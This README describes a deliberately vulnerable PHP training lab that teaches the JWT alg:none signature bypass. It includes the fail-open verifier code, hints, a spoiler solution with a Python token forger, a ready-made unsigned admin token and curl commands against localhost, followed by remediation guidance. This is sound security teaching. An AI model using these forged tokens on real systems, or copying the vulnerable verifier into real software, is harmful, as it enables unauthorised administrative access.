# PHP Lab 05 - JWT alg:none Bypass

[![CI](https://github.com/issamdbg/php-lab-jwt/actions/workflows/ci.yml/badge.svg)](https://github.com/issamdbg/php-lab-jwt/actions/workflows/ci.yml)
![PHP](https://img.shields.io/badge/PHP-8.1%2B-777bb4?logo=php&logoColor=white)
![Docker](https://img.shields.io/badge/Docker-ready-2496ed?logo=docker&logoColor=white)
![License](https://img.shields.io/badge/license-MIT-green.svg)
![Intentionally vulnerable](https://img.shields.io/badge/status-intentionally%20vulnerable-critical)

> **Aegis Labs · Lab 05** — A deliberately vulnerable PHP application that teaches the **JWT `alg:none` signature bypass** through a realistic developer API console, with **dynamic per-instance flags**, a guided challenge UI, an automated exploit, and a complete remediation guide. The JWT implementation is pure PHP from scratch — no Composer, no `firebase/php-jwt`, no external dependencies.

> [!WARNING]
> **Educational use only.** This repository contains intentionally insecure code. Run it on `127.0.0.1` only — never deploy it to a public server, shared hosting, or an untrusted network.

---

## Table of contents

- [Why this lab](#why-this-lab)
- [The target: Cobalt Console](#the-target-cobalt-console)
- [Vulnerability at a glance](#vulnerability-at-a-glance)
- [Architecture](#architecture)
- [Quick start](#quick-start)
- [The challenge](#the-challenge)
- [Solution (spoilers)](#solution-spoilers)
- [Dynamic flags](#dynamic-flags)
- [Remediation](#remediation)
- [Testing & CI](#testing--ci)
- [Project structure](#project-structure)
- [Aegis Labs series](#aegis-labs-series)
- [Disclaimer](#disclaimer)
- [License](#license)

---

## Why this lab

Most JWT tutorials stop at "decode the token on jwt.io". Real applications fail differently: developers hand-roll a verifier, read the `alg` header from the token itself, and add a convenience branch for unsigned tokens. This lab reproduces that exact fail-open mistake in readable, dependency-free PHP:

| Skill | What you practise |
|---|---|
| Source review | Trace the `auth_token` cookie / `Authorization: Bearer` header into `Jwt::verify()` |
| JWT anatomy | Decode base64url header, payload and signature segments by hand |
| Algorithm confusion | Understand why trusting the attacker-controlled `alg` header is fatal |
| Exploitation | Forge an unsigned `alg:none` admin token without knowing the HMAC secret |
| Impact | Explain how a verifier bypass escalates guest access to admin scope |
| Remediation | Pin the algorithm server-side, require a valid signature, enforce expiry |

**Vulnerability class:** CWE-347 (Improper Verification of Cryptographic Signature) / CWE-345 (Insufficient Verification of Data Authenticity)  
**Difficulty:** Medium · **Time:** 15-30 minutes · **Flag format:** `FLAG{jwt_<32 hex>}`

---

## The target: Cobalt Console

**Cobalt Console** is a small developer API console with a guest demo account (`guest` / `guest123`). Signing in issues a one-hour HS256 token that is accepted either as the `auth_token` cookie (used by the HTML pages) or as an `Authorization: Bearer <token>` header (used by the JSON API):

```text
http://127.0.0.1:8085/login.php
http://127.0.0.1:8085/dashboard.php
http://127.0.0.1:8085/admin.php
```

The operations team keeps two runtime secrets **outside** the public web root:

- `storage/flag.txt` — the per-instance lab flag, rendered only by `/admin.php` when the verified token carries `role=admin`.
- `storage/jwt_secret.txt` — the 64-hex-character HMAC secret used to sign and verify HS256 tokens.

The guest token carries `role=guest`. Your job is to reach the admin console and recover the flag without cracking the signing secret.

The token implementation lives in `src/Jwt.php`. It is **pure PHP from scratch** — base64url helpers, HS256 signing, verification and a display decoder in a single class. No Composer, no JWT library.

---

## Vulnerability at a glance

`src/Jwt.php`:

```php
$alg = strtolower((string) ($header['alg'] ?? ''));

// VULNERABLE (Aegis Lab 05):
// The verifier lets the attacker-controlled header choose the
// verification algorithm. "none" is treated as a valid choice and the
// payload is returned immediately — no signature check, no expiry check.
if ($alg === 'none') {
    return $payload;
}

if ($alg !== 'hs256') {
    return null;
}
```

Three problems compound here:

1. **Attacker-controlled algorithm.** The verifier reads `alg` from the token header instead of fixing the accepted algorithm in server code.
2. **Fail-open `none` branch.** When `alg` is `none`, `Jwt::verify()` returns the decoded payload *before* checking the signature or the `exp` claim.
3. **Authorization trusts unverified claims.** `public/admin.php` gates the flag solely on `$claims['role'] === 'admin'`. An unsigned token claiming `role=admin` opens the console.

The third segment of a forged token is simply empty, so the token ends with a dot: `base64url(header).base64url(payload).`

---

## Architecture

```mermaid
flowchart LR
    A["Browser / curl / exploit.py"] -->|"POST /api/login.php (guest/guest123)"| B["public/api/login.php"]
    B -->|"Jwt::issue(HS256)"| C["src/Jwt.php"]
    A -->|"Cookie auth_token or Authorization: Bearer"| D["src/Auth.php"]
    D --> E["Jwt::verify()"]
    E -->|"alg: none → early return, no signature or expiry check"| F["public/admin.php"]
    F -->|"role === admin"| G[("storage/flag.txt<br/>outside web root")]
    G -->|"rendered in #root-flag"| A
```

```text
public/                    # web root (only this directory is served)
├── index.php              # landing page, JWT anatomy + mission panel
├── login.php              # HTML sign-in (sets the auth_token cookie)
├── logout.php             # clears the cookie
├── dashboard.php          # claims summary + raw token inspector
├── admin.php              # requires role=admin, renders the flag
├── submit.php             # dynamic flag verification
├── api/
│   ├── login.php          # POST JSON or form credentials → HS256 Bearer token
│   └── me.php             # GET verified claims for a cookie / Bearer token
└── assets/lab.css

src/
├── bootstrap.php          # constants + shared includes
├── Jwt.php                # hand-rolled JWT (vulnerable alg:none path)
├── Auth.php               # token extraction, guest credentials, JSON helper
├── Flag.php               # dynamic flag generation / rotation / verification
└── layout.php             # shared layout + mission panel

storage/                   # runtime state, NOT web-accessible, git-ignored
├── flag.txt               # generated per instance: FLAG{jwt_<32 hex>}
└── jwt_secret.txt         # generated 64-hex-char HMAC secret

docs/fixed/Jwt.php         # drop-in fixed verifier for reference
```

---

## Quick start

### Option A - plain PHP (no Docker)

Requirements: **PHP 8.1+** (with built-in server) and **Python 3.9+** for the automated exploit and E2E test.

```bash
git clone https://github.com/issamdbg/php-lab-jwt.git
cd php-lab-jwt
./scripts/run.sh            # Linux / macOS
```

```powershell
git clone https://github.com/issamdbg/php-lab-jwt.git
cd php-lab-jwt
./scripts/run.ps1           # Windows PowerShell
```

Open <http://127.0.0.1:8085>. The first request generates `storage/flag.txt` and `storage/jwt_secret.txt` automatically.

### Option B - Docker Compose

```bash
docker compose up --build
# → http://127.0.0.1:8085
```

The compose file publishes the port on `127.0.0.1` only and stores runtime state in a named volume (`lab-storage`).

### Useful commands

| Task | Plain PHP | Docker |
|---|---|---|
| Start the lab | `./scripts/run.ps1` or `./scripts/run.sh` | `docker compose up --build` |
| Rotate flag + secret | `php scripts/reset.php` | `docker compose exec web php scripts/reset.php` |
| Run the exploit | `python3 solution/exploit.py --submit` | From the host: `python3 solution/exploit.py --submit` (port 8085 is published) |
| Run the E2E test | `python3 tests/e2e.py` | `docker build -t php-lab-jwt .` |

> If port `8085` is busy, set `LAB_PORT=9000` before running `run.ps1` / `run.sh`.

---

## The challenge

**Objective:** recover the per-instance flag stored in `storage/flag.txt` and submit it on `/submit.php` (or the form at the bottom of the application).

The demo guest account (`guest` / `guest123`) signs you in with `role=guest`. The admin console at `/admin.php` requires `role=admin` and displays the flag only for a token that `Jwt::verify()` accepts. Compare the token you were issued with what the verifier actually accepts.

### Hints

<details>
<summary>Hint 1 - Get a real token and inspect it</summary>

Sign in with `guest / guest123` and open `/dashboard.php`. The token inspector shows the raw JWT plus its decoded header and payload. You can also call `POST /api/login.php` with form-encoded or JSON credentials to get a Bearer token, then present it to `GET /api/me.php`.

</details>

<details>
<summary>Hint 2 - Read the verifier</summary>

Open `src/Jwt.php` and read `Jwt::verify()`. The `alg` value is taken from the token header. When it equals `none`, the method returns the payload early — before the signature and expiry checks. You do not need to crack the signing secret.

</details>

<details>
<summary>Hint 3 - Forge an unsigned admin token</summary>

Copy the guest claims, change `role` to `admin`, and build `base64url(header) + "." + base64url(payload) + "."` with `{"alg":"none","typ":"JWT"}` in the header. The third segment is empty, so the token ends with a dot. Send it as the `auth_token` cookie or an `Authorization: Bearer` header to `/admin.php` (the API equivalent is `/api/me.php`).

</details>

---

## Solution (spoilers)

<details>
<summary>Click to reveal the step-by-step solution</summary>

### 1. Confirm normal behaviour

```bash
curl -s -X POST http://127.0.0.1:8085/api/login.php \
  -d 'username=guest&password=guest123'
```

The response contains an HS256 token and the claims `{"sub":"guest","name":"Guest Developer","role":"guest",...}`.

```bash
curl -s http://127.0.0.1:8085/api/me.php -H "Authorization: Bearer <guest-token>"
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8085/admin.php \
  -H "Cookie: auth_token=<guest-token>"
# 403
```

### 2. Trace the verifier

```php
$alg = strtolower((string) ($header['alg'] ?? ''));

if ($alg === 'none') {
    return $payload;   // VULNERABLE: no signature check, no expiry check
}

if ($alg !== 'hs256') {
    return null;
}
```

Because the header is attacker-controlled, setting `alg` to `none` makes the verifier return any claims we like.

### 3. Forge the token

```python
import base64, json

def b64url(value: bytes) -> str:
    return base64.urlsafe_b64encode(value).rstrip(b"=").decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": "admin", "name": "Administrator", "role": "admin"}

token = b64url(json.dumps(header).encode()) + "." + b64url(json.dumps(payload).encode()) + "."
print(token)
```

A minimal forged token (header `{"alg":"none","typ":"JWT"}`, payload `{"sub":"admin","role":"admin"}`, empty signature) is:

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

### 4. Use the forged token

```bash
TOKEN='eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.'

# JSON API accepts the Bearer token and echoes the forged admin claims:
curl -s http://127.0.0.1:8085/api/me.php -H "Authorization: Bearer $TOKEN"

# Admin console renders the flag for role=admin:
curl -s http://127.0.0.1:8085/admin.php -H "Cookie: auth_token=$TOKEN" \
  | grep -o 'FLAG{jwt_[0-9a-f]\{32\}}'
```

### 5. Submit the flag

Open <http://127.0.0.1:8085/submit.php>, paste the flag, and verify — or let the automated exploit do everything:

```bash
python3 solution/exploit.py --submit
```

```text
[*] Target  : http://127.0.0.1:8085
[*] Guest   : POST /api/login.php -> HS256 token (role=guest)
[*] Forged  : alg=none token with role=admin (empty signature)
[+] /api/me.php accepted the forged token (role=admin)
[+] Flag recovered: FLAG{jwt_...}
[+] Submission : accepted
```

### 6. Prove the flag is dynamic

```bash
php scripts/reset.php
python3 solution/exploit.py --submit      # returns the new flag
```

`reset.php` rotates both the flag and the JWT signing secret: the old flag is rejected and previously issued HS256 guest tokens stop verifying, yet the `alg:none` exploit still works because the vulnerable verifier never touches the secret.

A full walkthrough — including manual token decoding, why it works, escalation impact and detection ideas — is in [`docs/WRITEUP.md`](docs/WRITEUP.md).

</details>

---

## Dynamic flags

The flag and the signing secret are **never committed and never hardcoded**:

- `Flag::rotate()` creates `FLAG{jwt_<32 hex>}` from `random_bytes(16)`.
- `Jwt::secret()` / `Jwt::rotateSecret()` creates a 32-byte (64-hex-character) HMAC secret from `random_bytes(32)`.
- Both live outside the document root in `storage/` (`flag.txt` mode `0640`, `jwt_secret.txt` mode `0600`), ignored by `.gitignore` and `.dockerignore`.
- `php scripts/reset.php` rotates both values. Every previously issued HS256 token stops verifying immediately.
- Flag verification uses `hash_equals()` (constant-time comparison), so the submit endpoint cannot be used as a timing oracle.
- Each fresh clone, container, or `php scripts/reset.php` call produces **new** values. Sharing a flag from a writeup is useless.
- The E2E test rotates mid-run and asserts that the old guest token is rejected, the stale flag is rejected, and the exploit recovers the rotated flag.

---

## Remediation

The fix is not to blacklist the string `none` — it is to stop letting the token choose its own verification algorithm:

```php
// Fixed: the algorithm is pinned server-side and the signature is always verified.
if (($header['alg'] ?? null) !== 'HS256') {
    return null;
}

$expected = self::b64urlEncode(
    hash_hmac('sha256', "$encodedHeader.$encodedPayload", self::secret(), true)
);

if (!hash_equals($expected, $signature)) {
    return null;
}

// exp is mandatory and checked after the signature.
if (!array_key_exists('exp', $payload) || !is_int($payload['exp']) || time() >= $payload['exp']) {
    return null;
}
```

A complete drop-in fixed verifier is provided in [`docs/fixed/Jwt.php`](docs/fixed/Jwt.php).

**Defence in depth**

- In production, use a maintained JWT library (for example `firebase/php-jwt` or `lcobucci/jwt`) instead of hand-rolled crypto; this lab is dependency-free only for teaching.
- Pin the accepted algorithm in server code, reject unsigned tokens and empty signature segments, and verify the signature before reading any claim.
- Require and validate `exp`, check `nbf`/`iat`, and add `iss`/`aud` where relevant.
- Do not trust `role` from a token alone: look the subject up server-side and authorise from current state.
- Keep secrets outside the web root, rotate them, and use `HttpOnly`, `SameSite` and (on HTTPS) `Secure` cookies.
- Log and alert on tokens presenting `alg: none` or missing signature segments.

See [`docs/REMEDIATION.md`](docs/REMEDIATION.md) for the full vulnerable-vs-fixed diff, defence-in-depth controls, and a regression test checklist.

---

## Testing & CI

The repository ships with a zero-dependency end-to-end test that starts the PHP built-in server on a free local port and verifies:

1. the landing page renders and the guest login flow (`guest / guest123`) issues a signed HS256 token accepted by `/api/me.php`;
2. the guest token receives `403` on `/admin.php` and anonymous access receives `401`;
3. `solution/exploit.py` forges an `alg:none` admin token, `/api/me.php` accepts it, and the exploit recovers the current flag from `/admin.php`; `/submit.php` accepts it;
4. rotating the flag also rotates the signing secret: the old guest token is rejected (`401`), the stale flag is rejected, and the exploit recovers the rotated flag.

```bash
python3 tests/e2e.py
# PASS  php-lab-jwt end-to-end  (flag1=FLAG{jwt_025655...  flag2=FLAG{jwt_32f717...)
```

GitHub Actions runs on every push and pull request:

- **PHP 8.3 & 8.4** - `php -l` across all sources + `tests/e2e.py`
- **Docker** - image build check

Run the same checks locally:

```bash
find . -name '*.php' -not -path './storage/*' -print0 | xargs -0 -n1 php -l
python3 tests/e2e.py
docker build -t php-lab-jwt .
```

---

## Project structure

```text
php-lab-jwt/
├── README.md                     # this file
├── LICENSE                       # MIT
├── Dockerfile / compose.yaml     # container setup (127.0.0.1 only)
├── php.ini                       # production-like runtime settings
├── public/                       # web root
│   ├── index.php                 # landing page + JWT anatomy + mission panel
│   ├── login.php                 # HTML sign-in, sets auth_token cookie
│   ├── logout.php                # clears the cookie
│   ├── dashboard.php             # claims + raw token inspector
│   ├── admin.php                 # role=admin gate, renders the flag
│   ├── submit.php                # flag verification
│   ├── api/
│   │   ├── login.php             # POST JSON/form credentials → HS256 token
│   │   └── me.php                # GET verified claims
│   └── assets/lab.css            # UI stylesheet (no external deps)
├── src/
│   ├── bootstrap.php             # constants and includes
│   ├── Jwt.php                   # pure-PHP JWT (vulnerable alg:none path)
│   ├── Auth.php                  # cookie/Bearer extraction + guest account
│   ├── Flag.php                  # dynamic flag lifecycle
│   └── layout.php                # shared layout and mission panel
├── storage/                      # runtime state (git-ignored)
├── scripts/
│   ├── reset.php                 # rotate the flag and JWT secret
│   └── run.ps1 / run.sh          # plain-PHP launchers
├── solution/exploit.py           # automated PoC (stdlib only)
├── tests/e2e.py                  # end-to-end test (stdlib only)
├── docs/
│   ├── WRITEUP.md                # full offensive walkthrough
│   ├── REMEDIATION.md            # vulnerable vs fixed code
│   └── fixed/Jwt.php             # drop-in fixed verifier
└── .github/workflows/ci.yml      # lint, E2E, Docker build
```

---

## Aegis Labs series

| # | Lab | Repo | Focus |
|---|---|---|---|
| 01 | Remote File Inclusion | [`php-lab-rfi`](https://github.com/issamdbg/php-lab-rfi) | `allow_url_include`, attacker-hosted PHP |
| 02 | Local File Inclusion | [`php-lab-lfi`](https://github.com/issamdbg/php-lab-lfi) | Traversal, filter bypass, include to disclosure |
| 03 | SQL Injection | [`php-lab-sql-injection`](https://github.com/issamdbg/php-lab-sql-injection) | Auth bypass, UNION extraction |
| 04 | Session Hijacking | [`php-lab-session-hijack`](https://github.com/issamdbg/php-lab-session-hijack) | Predictable session IDs, cookie weaknesses |
| **05** | **JWT (`alg:none`)** | **`php-lab-jwt`** (this repo) | Hand-rolled JWT, signature bypass |

---

## Disclaimer

This project is provided **for education and authorised security testing only**. It is intentionally vulnerable. The author is not responsible for misuse, damage, or legal consequences resulting from running or adapting this code outside a controlled, local environment. Only test systems you own or have explicit written permission to test.

---

## License

[MIT](LICENSE) © 2026 ISSAM (issamdbg)
